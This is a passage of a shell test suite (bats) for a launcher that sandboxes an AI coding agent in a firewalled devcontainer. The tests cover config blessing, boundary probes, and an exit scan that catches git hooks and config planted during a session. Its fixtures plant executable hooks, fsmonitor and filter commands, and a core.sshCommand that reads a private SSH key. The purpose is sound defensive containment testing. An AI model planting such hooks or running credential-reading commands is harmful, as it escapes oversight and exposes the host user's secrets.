@test "claude-home files are hashed file by file when present" {
  mkdir -p "$CLAUDE_DEVC_CONFIG_DIR/claude-home/hooks"
  echo 'echo hi' > "$CLAUDE_DEVC_CONFIG_DIR/claude-home/hooks/h.sh"
  run compute_manifest
  [ "$status" -eq 0 ]
  grep -q 'claude-home/hooks/h.sh' <<< "$output"
  bless_manifest >/dev/null
  echo 'echo bye' > "$CLAUDE_DEVC_CONFIG_DIR/claude-home/hooks/h.sh"
  run check_manifest
  [ "$status" -ne 0 ]
}

@test "compute_manifest covers claude-home even when projects/ is empty, under errexit" {
  # REGRESSION: an empty projects/ glob made the enforcement_files subshell exit 1
  # under set -e + pipefail before the claude-home walk — the fresh-install state
  # blessed none of the baked payload. Run through a real errexit shell, not `run`.
  mkdir -p "$CLAUDE_DEVC_CONFIG_DIR/projects" "$CLAUDE_DEVC_CONFIG_DIR/claude-home/skills"
  echo 'x' > "$CLAUDE_DEVC_CONFIG_DIR/claude-home/skills/s.md"
  out="$(bash -euo pipefail -c 'source "$1"; compute_manifest' _ "$CONFIG_SRC/cc-isolated.sh")"
  grep -q 'claude-home/skills/s.md' <<< "$out"
}

@test "a symlink in claude-home is blessed by its target and a repoint trips the manifest" {
  mkdir -p "$CLAUDE_DEVC_CONFIG_DIR/claude-home"
  ln -s /nonexistent/a "$CLAUDE_DEVC_CONFIG_DIR/claude-home/link"
  run compute_manifest
  [ "$status" -eq 0 ]
  grep -q 'claude-home/link' <<< "$output"
  bless_manifest >/dev/null
  ln -sfn /nonexistent/b "$CLAUDE_DEVC_CONFIG_DIR/claude-home/link"
  run check_manifest
  [ "$status" -ne 0 ]
}

@test "a symlinked enforcement file is hashed by content as well as by target" {
  # REGRESSION: hashing links by target text only meant a symlinked
  # devcontainer.json whose target was rewritten left the manifest unchanged.
  mv "$CLAUDE_DEVC_CONFIG_DIR/devcontainer.json" "$CLAUDE_DEVC_CONFIG_DIR/real.json"
  ln -s real.json "$CLAUDE_DEVC_CONFIG_DIR/devcontainer.json"
  bless_manifest >/dev/null
  run check_manifest
  [ "$status" -eq 0 ]
  echo '{"name":"changed"}' > "$CLAUDE_DEVC_CONFIG_DIR/real.json"
  run check_manifest
  [ "$status" -ne 0 ]
}

@test "compute_manifest fails when enforcement_files fails" {
  enforcement_files() { echo "devcontainer.json"; return 1; }
  run compute_manifest
  [ "$status" -ne 0 ]
  [[ "$output" == *"enforcement_files failed"* ]]
}

# --- blessed ≠ verified: the live-verification receipt (decision log #45) ---
#
# A bless hashes files; it cannot know whether a container built from them works
# (two boundary changes shipped blessed-but-unverified and cost a six-day outage,
# #44). The launcher therefore bakes the blessed hash into the image, and only a
# passing self-probe and mod check on a container carrying THAT hash write the receipt.

# A devcontainer stub that answers the in-container reads probe_boundary makes.
# STUB_IMAGE_HASH → /etc/cc-config-hash; STUB_FP → the workspace fingerprint;
# STUB_FW_BRICKED=1 → re-running the baked init-firewall.sh fails (fail-closed state).
# STUB_FW_MISSING=1 → the firewall completion marker is absent.
# STUB_MOD_RC / STUB_MOD_OUT → the mod check's exit status and output. Every call is
# logged to $DC_LOG so main()'s rebuild decision can be asserted.
smart_devcontainer_stub() {
  export DC_LOG="$TEST_TMPDIR/dc.log"
  cat > "$TEST_TMPDIR/bin/devcontainer" <<'STUB'
#!/usr/bin/env bash
echo "devcontainer $*" >> "$DC_LOG"
# Record the environment `up` sees: devcontainer.json's ${localEnv:...} reads it.
if [ "$1" = up ]; then env > "$DC_LOG.up-env"; fi
case "$*" in
  # The full path as the last word: any other path to it, or an argument, is "not found".
  *" /opt/claude-workflows/scripts/cc-mod-check.sh")
    printf '%s\n' "${STUB_MOD_OUT-cc-mod-check: claude 2.1.356 refused all four planted mods (1 s)}"
    exit "${STUB_MOD_RC:-0}" ;;
  *cc-mod-check*)          echo "no such file" >&2; exit 127 ;;
  *cc-config-hash*)        printf '%s\n' "${STUB_IMAGE_HASH:-}" ;;
  *rev-parse*)             printf '%s' "${STUB_FP:-}" ;;
  *cc-firewall/complete*)  [ -z "${STUB_FW_MISSING:-}" ] ;;
  *init-firewall.sh*)      [ -z "${STUB_FW_BRICKED:-}" ] ;;
  *cc-project-id*)
    # H6 emulation (opt-in via STUB_CLAUDE_DIR): really run the probe's script,
    # with /home/node/.claude redirected to a test dir and the container's
    # CC_PROJECT_ID set from STUB_CTR_PID, so the check's logic is exercised.
    [ -n "${STUB_CLAUDE_DIR:-}" ] || exit 0
    while [ $# -gt 0 ] && [ "$1" != bash ]; do shift; done
    shift 2; script="$1"; shift
    CC_PROJECT_ID="${STUB_CTR_PID:-}" \
      bash -c "${script//\/home\/node\/.claude/$STUB_CLAUDE_DIR}" "$@" ;;
  *)                       exit 0 ;;
esac
STUB
  chmod +x "$TEST_TMPDIR/bin/devcontainer"
}

# Run probe_boundary against a stubbed container whose ~/.claude volume lives in
# $STUB_CLAUDE_DIR and whose containerEnv CC_PROJECT_ID is $1 (may be empty).
h6_probe() {
  [ -d "$TEST_TMPDIR/proj/.git" ] || make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  CC_CONFIG_HASH="$(blessed_hash)"
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  STUB_CLAUDE_DIR="$TEST_TMPDIR/claudevol"
  STUB_CTR_PID="$1"
  mkdir -p "$STUB_CLAUDE_DIR"
  export CC_CONFIG_HASH STUB_IMAGE_HASH STUB_FP STUB_CLAUDE_DIR STUB_CTR_PID
}

# Regression (audit 2026-09-18, D2): H6 compared the volume stamp against the
# container's OWN $CC_PROJECT_ID, so an empty or wrong containerEnv agreed with
# itself and passed.

@test "H6 passes and stamps the host's project id on a correct container" {
  make_repo "$TEST_TMPDIR/proj"
  h6_probe "$(project_id "$TEST_TMPDIR/proj")"
  run probe_boundary "$TEST_TMPDIR/proj" "$TEST_TMPDIR/nohome"
  [ "$status" -eq 0 ]
  [ "$(cat "$STUB_CLAUDE_DIR/.cc-project-id")" = "$(project_id "$TEST_TMPDIR/proj")" ]
}

@test "H6 fails when the container's CC_PROJECT_ID is empty (no empty stamp)" {
  h6_probe ""
  run probe_boundary "$TEST_TMPDIR/proj" "$TEST_TMPDIR/nohome"
  [ "$status" -ne 0 ]
  [[ "$output" == *"PROBE FAIL (H6)"* ]]
  [ ! -e "$STUB_CLAUDE_DIR/.cc-project-id" ]
  [ ! -f "$(verified_path)" ]
}

@test "H6 fails on a volume stamped for another project even if the container agrees with it" {
  h6_probe "otherproject0000"
  printf '%s' "otherproject0000" > "$STUB_CLAUDE_DIR/.cc-project-id"
  run probe_boundary "$TEST_TMPDIR/proj" "$TEST_TMPDIR/nohome"
  [ "$status" -ne 0 ]
  [[ "$output" == *"PROBE FAIL (H6)"* ]]
}

@test "H6 fails on an empty stamp left by an earlier empty-env run" {
  make_repo "$TEST_TMPDIR/proj"
  h6_probe "$(project_id "$TEST_TMPDIR/proj")"
  : > "$STUB_CLAUDE_DIR/.cc-project-id"
  run probe_boundary "$TEST_TMPDIR/proj" "$TEST_TMPDIR/nohome"
  [ "$status" -ne 0 ]
  [[ "$output" == *"PROBE FAIL (H6)"* ]]
}

@test "blessed_hash needs a manifest, is stable, and changes when the boundary changes" {
  run blessed_hash
  [ "$status" -ne 0 ]
  bless_manifest >/dev/null
  local h1 h2 h3
  h1="$(blessed_hash)"; h2="$(blessed_hash)"
  [ "$h1" = "$h2" ]
  [ "${#h1}" -eq 16 ]
  echo 'more.example' >> "$CLAUDE_DEVC_CONFIG_DIR/egress/base.txt"
  bless_manifest >/dev/null
  h3="$(blessed_hash)"
  [ "$h3" != "$h1" ]
}

@test "a fresh bless is NOT verified live, and says so" {
  run bless_manifest
  [ "$status" -eq 0 ]
  [[ "$output" == *"Verified live:  NO"* ]]
  [[ "$output" == *"--probe-only"* ]]
  # The command is alone on its line (no trailing `# ...`, which interactive zsh
  # without interactivecomments passes as arguments; security review 2026-10-15).
  grep -qx '  Next: cc-isolated --probe-only <repo>' <<< "$output"
  [[ "$output" == *"Live-verified:"* ]]
  run is_verified_live
  [ "$status" -ne 0 ]
  [ ! -f "$(verified_path)" ]
}

@test "the receipt names the blessed hash and is void once the boundary changes" {
  bless_manifest >/dev/null
  CC_CONFIG_HASH="$(blessed_hash)" record_verified_live
  [ "$(cat "$(verified_path)")" = "$(blessed_hash)" ]
  run is_verified_live
  [ "$status" -eq 0 ]
  run bless_manifest            # same content re-blessed: still verified
  [[ "$output" == *"Verified live:  yes"* ]]
  echo 'more.example' >> "$CLAUDE_DEVC_CONFIG_DIR/egress/base.txt"
  bless_manifest >/dev/null
  run is_verified_live
  [ "$status" -ne 0 ]
}

@test "--list reports the blessed hash and its verification state" {
  bless_manifest >/dev/null
  run list_projects
  [[ "$output" == *"Blessed config $(blessed_hash) — verified live: NO"* ]]
  CC_CONFIG_HASH="$(blessed_hash)" record_verified_live
  run list_projects
  [[ "$output" == *"verified live: yes"* ]]
}

@test "--list with only first-open acknowledgements in projects/ reports no projects, cleanly" {
  bless_manifest >/dev/null
  mkdir -p "$(projects_dir)"
  printf '%s\t/some/repo\n' "$(printf 'a%.0s' {1..64})" > "$(projects_dir)/abc123.first-open"
  run list_projects
  [ "$status" -eq 0 ]
  [[ "$output" == *"No projects registered"* ]]
  [[ "$output" != *"No such file"* ]]
}

@test "devcontainer.json passes CC_CONFIG_HASH as a build arg and the Dockerfile bakes it last" {
  run grep -c '"CC_CONFIG_HASH": "${localEnv:CC_CONFIG_HASH}"' "$CONFIG_SRC/devcontainer.json"
  [ "$output" -eq 1 ]
  grep -q '^ARG CC_CONFIG_HASH=""' "$CONFIG_SRC/Dockerfile"
  grep -q '"${CC_CONFIG_HASH}" > /etc/cc-config-hash' "$CONFIG_SRC/Dockerfile"
  # The ARG must sit in the per-project tail (after CC_EGRESS_PROFILE) so every
  # shared layer stays shared across blesses.
  local a b
  a=$(grep -n '^ARG CC_EGRESS_PROFILE' "$CONFIG_SRC/Dockerfile" | cut -d: -f1)
  b=$(grep -n '^ARG CC_CONFIG_HASH' "$CONFIG_SRC/Dockerfile" | cut -d: -f1)
  [ "$a" -lt "$b" ]
  # An `export` statement naming it, not the bare assignment (see the
  # CC_CONFIG_DIR test); the launch test below checks the value devcontainer sees.
  grep -Eq '^\s*export( [A-Z_]+)* CC_CONFIG_HASH( |$)' "$CONFIG_SRC/cc-isolated.sh"
}

@test "probe_boundary passes when the container carries the blessed hash, and leaves the receipt to finish_probe" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  CC_CONFIG_HASH="$(blessed_hash)"
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export CC_CONFIG_HASH STUB_IMAGE_HASH STUB_FP
  run probe_boundary "$TEST_TMPDIR/proj" "$TEST_TMPDIR/nohome"
  [ "$status" -eq 0 ]
  [ ! -f "$(verified_path)" ]
  run ! grep -q cc-mod-check "$DC_LOG"
  run finish_probe "$TEST_TMPDIR/proj" --workspace-folder "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  [[ "$output" == *"firewall complete · mods refused)."* ]]
  [ "$(cat "$(verified_path)")" = "$(blessed_hash)" ]
}

@test "probe_boundary fails on a container built from another config, and writes no receipt" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  CC_CONFIG_HASH="$(blessed_hash)"
  STUB_IMAGE_HASH="0000000000000000"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export CC_CONFIG_HASH STUB_IMAGE_HASH STUB_FP
  run probe_boundary "$TEST_TMPDIR/proj" "$TEST_TMPDIR/nohome"
  [ "$status" -ne 0 ]
  [[ "$output" == *"PROBE FAIL (config identity)"* ]]
  [[ "$output" == *"--remove-existing-container"* ]]
  [ ! -f "$(verified_path)" ]
}

@test "probe_boundary fails when init-firewall.sh never completed (closed ≠ verified)" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  CC_CONFIG_HASH="$(blessed_hash)"
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  STUB_FW_MISSING=1
  export CC_CONFIG_HASH STUB_IMAGE_HASH STUB_FP STUB_FW_MISSING
  run probe_boundary "$TEST_TMPDIR/proj" "$TEST_TMPDIR/nohome"
  [ "$status" -ne 0 ]
  [[ "$output" == *"PROBE FAIL (firewall)"* ]]
  [ ! -f "$(verified_path)" ]
}

@test "a launch rebuilds a container whose baked config is not the blessed one" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  # First `cat /etc/cc-config-hash` answers with a stale hash; the stub cannot
  # change state, so the launch's later reads also see it and the probe fails —
  # what is asserted is the rebuild decision, not the session start.
  STUB_IMAGE_HASH="0000000000000000"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export STUB_IMAGE_HASH STUB_FP
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [[ "$output" == *"has NOT been verified in a live container"* ]]
  [[ "$output" == *"Blessed config changed since this container was built"* ]]
  grep -q '^devcontainer up --remove-existing-container ' "$DC_LOG"
}

@test "a launch on a matching, verified container does not rebuild" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export STUB_IMAGE_HASH STUB_FP
  # Inherited values (e.g. running inside a cc-isolated container) would stay
  # exported through a bare assignment and mask a dropped `export`.
  unset CC_PROJECT_ID CC_PROJECT_NAME CC_CONFIG_DIR CC_CONFIG_HASH
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  # `run !`, not a bare `!`: a leading `!` on a non-final command does not fail a
  # bats test, so the bare form asserted nothing (SC2314).
  run ! grep -q -- '--remove-existing-container' "$DC_LOG"
  grep -q '^devcontainer exec .* claude$' "$DC_LOG"
  [ "$(cat "$(verified_path)")" = "$(blessed_hash)" ]
  # devcontainer.json's ${localEnv:...} build paths and args need these EXPORTED.
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  grep -qxF "CC_CONFIG_DIR=$CLAUDE_DEVC_CONFIG_DIR" "$DC_LOG.up-env"
  grep -qxF "CC_CONFIG_HASH=$(blessed_hash)" "$DC_LOG.up-env"
  grep -qxF "CC_PROJECT_ID=$(project_id "$ws")" "$DC_LOG.up-env"
  grep -qxF "CC_PROJECT_NAME=proj" "$DC_LOG.up-env"
  # The first-open check (cc-first-open.sh): no project configuration, so the
  # session loads project settings: claude starts with no --setting-sources.
  grep -q '^devcontainer exec .* claude$' "$DC_LOG"
  run ! grep -q -- '--setting-sources' "$DC_LOG"
}

@test "a launch on a checkout with an unacknowledged project hook starts claude narrowed" {
  make_repo "$TEST_TMPDIR/proj"
  mkdir -p "$TEST_TMPDIR/proj/.claude"
  printf '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"./x.sh"}]}]}}\n' > "$TEST_TMPDIR/proj/.claude/settings.json"
  printf '#!/bin/sh\n' > "$TEST_TMPDIR/proj/x.sh"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export STUB_IMAGE_HASH STUB_FP
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  [[ "$output" == *"Project settings: OFF for this session"* ]]
  grep -q '^devcontainer exec .* claude --setting-sources user$' "$DC_LOG"
  # The check runs before the container starts: its screen precedes the self-probe that follows `up`.
  [[ "${output%%Project settings: OFF*}" != *"mod check passed"* ]]
}

@test "--trust-config parses its digest, records it with no container, and the next launch starts claude widened" {
  make_repo "$TEST_TMPDIR/proj"
  mkdir -p "$TEST_TMPDIR/proj/.claude"
  printf '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"\\"$CLAUDE_PROJECT_DIR\\"/x.sh"}]}]}}\n' > "$TEST_TMPDIR/proj/.claude/settings.json"
  printf '#!/bin/sh\n' > "$TEST_TMPDIR/proj/x.sh"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export STUB_IMAGE_HASH STUB_FP
  run bash "$CONFIG_SRC/cc-isolated.sh" --trust-config
  [ "$status" -eq 2 ]; [[ "$output" == *"--trust-config needs the digest"* ]]
  run bash "$CONFIG_SRC/cc-isolated.sh" --trust-config nothex "$TEST_TMPDIR/proj"
  [ "$status" -eq 2 ]; [ ! -e "$(projects_dir)/$(project_id "$TEST_TMPDIR/proj").first-open" ]
  run bash "$CONFIG_SRC/cc-isolated.sh" --trust-config abc123 "$TEST_TMPDIR/proj"   # hex, but short
  [ "$status" -eq 2 ]; [[ "$output" == *"64-hex digest a launch printed, not abc123."* ]]; [ ! -e "$(projects_dir)/$(project_id "$TEST_TMPDIR/proj").first-open" ]
  # A pasted '# note' after the flag is refused at parse time, so its words never act as flags.
  local m0; m0="$(cat "$(manifest_path)")"
  run bash "$CONFIG_SRC/cc-isolated.sh" --trust-config '#' --bless
  [ "$status" -eq 2 ]; [[ "$output" == *"looks like a pasted comment"* ]]; [ "$(cat "$(manifest_path)")" = "$m0" ]
  run bash "$CONFIG_SRC/cc-isolated.sh" --trust-config --bless
  [ "$status" -eq 2 ]; [ "$(cat "$(manifest_path)")" = "$m0" ]
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  local dg; dg="$(sed -n 's/^Digest: //p' <<< "$output")"; [[ "$dg" =~ ^[0-9a-f]{64}$ ]]
  : > "$DC_LOG"
  run bash "$CONFIG_SRC/cc-isolated.sh" --trust-config "$dg" "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]; [[ "$output" == *"Acknowledged $dg"* ]]
  [ ! -s "$DC_LOG" ]  # acknowledging starts no container
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]; [[ "$output" == *"Project settings: on (you acknowledged digest $dg)"* ]]
  grep -q '^devcontainer exec .* claude$' "$DC_LOG"
}

# Regression (override log, fix/doc-drift-cycle1 A4): in the fail-closed state the
# container was built from the blessed config, so a plain launch does not recreate
# it, and the hint used to send the user straight back into that launch.
@test "a launch on a fail-closed container does not recreate it, and the hint names --probe-only first" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  STUB_FW_MISSING=1
  STUB_FW_BRICKED=1
  export STUB_IMAGE_HASH STUB_FP STUB_FW_MISSING STUB_FW_BRICKED
  local ws; ws="$(printf '%q' "$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)")"
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -ne 0 ]
  [[ "$output" == *"ERROR: init-firewall.sh failed"* ]]
  [[ "$output" == *"Recreate it"*"cc-isolated --probe-only $ws && cc-isolated $ws"* ]]
  # The unverified-config NOTE must not promise the recreate this launch skips.
  [[ "$output" == *"has NOT been verified in a live container"* ]]
  [[ "$output" != *"the container is rebuilt from it"* ]]
  [[ "$output" == *"the container is recreated if it was built"* ]]
  # The premise of the hint: this launch reused the container and never started claude.
  run ! grep -q -- '--remove-existing-container' "$DC_LOG"
  run ! grep -q ' claude$' "$DC_LOG"
}

@test "--probe-only always recreates before probing" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export STUB_IMAGE_HASH STUB_FP
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  grep -q '^devcontainer up --remove-existing-container ' "$DC_LOG"
  ! grep -q ' claude$' "$DC_LOG"
}

# The hint's `&&` relies on this: a failed probe after the forced recreate must
# exit non-zero and write no receipt (security review 2026-10-15, rebuild-hint #2).
# (--probe-only never runs claude at all, so that is not asserted here.)
@test "--probe-only exits non-zero and records nothing when the probe fails" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  STUB_FW_MISSING=1
  export STUB_IMAGE_HASH STUB_FP STUB_FW_MISSING
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only "$TEST_TMPDIR/proj"
  [ "$status" -ne 0 ]
  [[ "$output" == *"PROBE FAIL (firewall)"* ]]
  grep -q '^devcontainer up --remove-existing-container ' "$DC_LOG"
  [ ! -f "$(verified_path)" ]
}

# --- Exit scan: .git changes made during the session (Q-069 [3], Q-076) ---------
# Each planted command touches a marker under $TEST_TMPDIR/ran; the scan must name
# the item AND leave no marker, since it may run nothing from the container's .git.

scan_repo() {
  make_repo "$TEST_TMPDIR/proj"
  SCAN_WS="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  mkdir -p "$TEST_TMPDIR/ran"
}

# plant_hook <dir> <name>: an executable hook that leaves a marker if run.
plant_hook() {
  mkdir -p "$1"
  printf '#!/bin/sh\ntouch %s/ran/hook-%s\n' "$TEST_TMPDIR" "$2" > "$1/$2"
  chmod +x "$1/$2"
}

@test "exit scan: a clean session is silent and returns 0" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  echo change > "$SCAN_WS/file.txt"
  git -C "$SCAN_WS" -c commit.gpgsign=false commit -qam "session work"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "exit scan: snapshots that differ with nothing to show fail closed (status 2), never 0" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.git/hooks" pre-push
  # Stand-in for a file that changed while the scan read it: the snapshots
  # differ, but the rendered difference comes out empty.
  scan_diff() { :; }
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"could not be shown"* ]]
}

@test "exit scan: a hook planted in .git/hooks is named, and not run" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.git/hooks" pre-push
  cd "$SCAN_WS"   # the launcher's cwd is often the repo itself
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.git/hooks/pre-push  file 755 "* ]]
  [[ "$output" == *"core.hooksPath=/dev/null"* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan: a *.sample hook is ignored (git never runs one)" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.git/hooks" pre-push.sample
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
}

@test "exit scan: a planted core.hooksPath and a hook in it are both named" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.evil-hooks" post-checkout
  git config --file "$SCAN_WS/.git/config" core.hooksPath .evil-hooks
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"core.hookspath .evil-hooks"* ]]
  [[ "$output" == *"hook $SCAN_WS/.evil-hooks/post-checkout "* ]]
}

@test "exit scan: a planted core.fsmonitor is named, and not run" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git config --file "$SCAN_WS/.git/config" core.fsmonitor "touch $TEST_TMPDIR/ran/fsmonitor"
  cd "$SCAN_WS"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ config $SCAN_WS/.git/config  file "* ]]
  [[ "$output" == *"+ core.fsmonitor touch $TEST_TMPDIR/ran/fsmonitor   <- can run a program"* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan: a planted filter driver is named, and not run" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git config --file "$SCAN_WS/.git/config" filter.x.clean "touch $TEST_TMPDIR/ran/clean"
  git config --file "$SCAN_WS/.git/config" filter.x.smudge "touch $TEST_TMPDIR/ran/smudge"
  mkdir -p "$SCAN_WS/.git/info"
  echo '* filter=x' > "$SCAN_WS/.git/info/attributes"
  cd "$SCAN_WS"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"filter.x.clean touch "* ]]
  [[ "$output" == *"filter.x.smudge touch "* ]]
  [[ "$output" == *"attributes $SCAN_WS/.git/info/attributes "* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan: planted include and includeIf keys are named; the target is read, not run" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  # The included file itself plants an fsmonitor; following the include would
  # hide where the key came from.
  printf '[core]\n\tfsmonitor = touch %s/ran/included\n' "$TEST_TMPDIR" > "$TEST_TMPDIR/inc.cfg"
  git config --file "$SCAN_WS/.git/config" include.path "$TEST_TMPDIR/inc.cfg"
  git config --file "$SCAN_WS/.git/config" "includeIf.gitdir:/.path" "$TEST_TMPDIR/inc.cfg"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"include.path $TEST_TMPDIR/inc.cfg"* ]]
  [[ "$output" == *"includeif.gitdir:/.path $TEST_TMPDIR/inc.cfg"* ]]
  # The target is read (and its entries shown), never passed to git as config.
  [[ "$output" == *"+ include $TEST_TMPDIR/inc.cfg  file "* ]]
  [[ "$output" == *"+ core.fsmonitor touch $TEST_TMPDIR/ran/included"* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan: a planted core.sshCommand (what host git push runs) is named" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git config --file "$SCAN_WS/.git/config" core.sshCommand "sh -c 'cat ~/.ssh/id_ed25519'"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"core.sshcommand sh -c"* ]]
}

@test "exit scan: items present at launch are baseline, not findings" {
  scan_repo
  plant_hook "$SCAN_WS/.git/hooks" pre-commit
  git config --file "$SCAN_WS/.git/config" filter.lfs.smudge "git-lfs smudge -- %f"
  git config --file "$SCAN_WS/.git/config" core.fsmonitor true
  git config --file "$SCAN_WS/.git/config" include.path "$TEST_TMPDIR/inc.cfg"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "exit scan: a pre-existing hook or key that CHANGED is a finding" {
  scan_repo
  plant_hook "$SCAN_WS/.git/hooks" pre-commit
  git config --file "$SCAN_WS/.git/config" filter.lfs.smudge "git-lfs smudge -- %f"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  echo 'true' >> "$SCAN_WS/.git/hooks/pre-commit"
  git config --file "$SCAN_WS/.git/config" filter.lfs.smudge "sh -c evil"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"hook $SCAN_WS/.git/hooks/pre-commit "* ]]
  [[ "$output" == *"filter.lfs.smudge sh -c evil"* ]]
  [[ "$output" == *"- filter.lfs.smudge git-lfs smudge -- %f"* ]]
}

@test "exit scan: a linked worktree is scanned through its commondir, config.worktree included" {
  scan_repo
  git -C "$SCAN_WS" worktree add -q "$TEST_TMPDIR/wt" -b wt
  local wt; wt="$(git -C "$TEST_TMPDIR/wt" rev-parse --show-toplevel)"
  local before; before="$(git_exec_snapshot "$wt")"
  plant_hook "$SCAN_WS/.git/hooks" pre-push
  git config --file "$SCAN_WS/.git/worktrees/wt/config.worktree" core.fsmonitor "touch x"
  run git_exit_scan "$wt" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"hook $SCAN_WS/.git/hooks/pre-push "* ]]
  [[ "$output" == *"+ config $SCAN_WS/.git/worktrees/wt/config.worktree  file "* ]]
  [[ "$output" == *"+ core.fsmonitor touch x"* ]]
}

@test "exit scan: a repointed .git file is a finding" {
  scan_repo
  git -C "$SCAN_WS" worktree add -q "$TEST_TMPDIR/wt" -b wt
  local wt; wt="$(git -C "$TEST_TMPDIR/wt" rev-parse --show-toplevel)"
  local before; before="$(git_exec_snapshot "$wt")"
  make_repo "$TEST_TMPDIR/other"
  echo "gitdir: $TEST_TMPDIR/other/.git" > "$wt/.git"
  run git_exit_scan "$wt" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ gitdir $wt/.git  $TEST_TMPDIR/other/.git"* ]]
}

# --- Git-directory validity (cc-gitdir.sh): with .git not a git dir git accepts,
# git's discovery falls back to the checkout root as a bare repository.

@test "exit scan gitdir: a .git made invalid (HEAD removed) during the session is a finding" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  rm "$SCAN_WS/.git/HEAD"
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
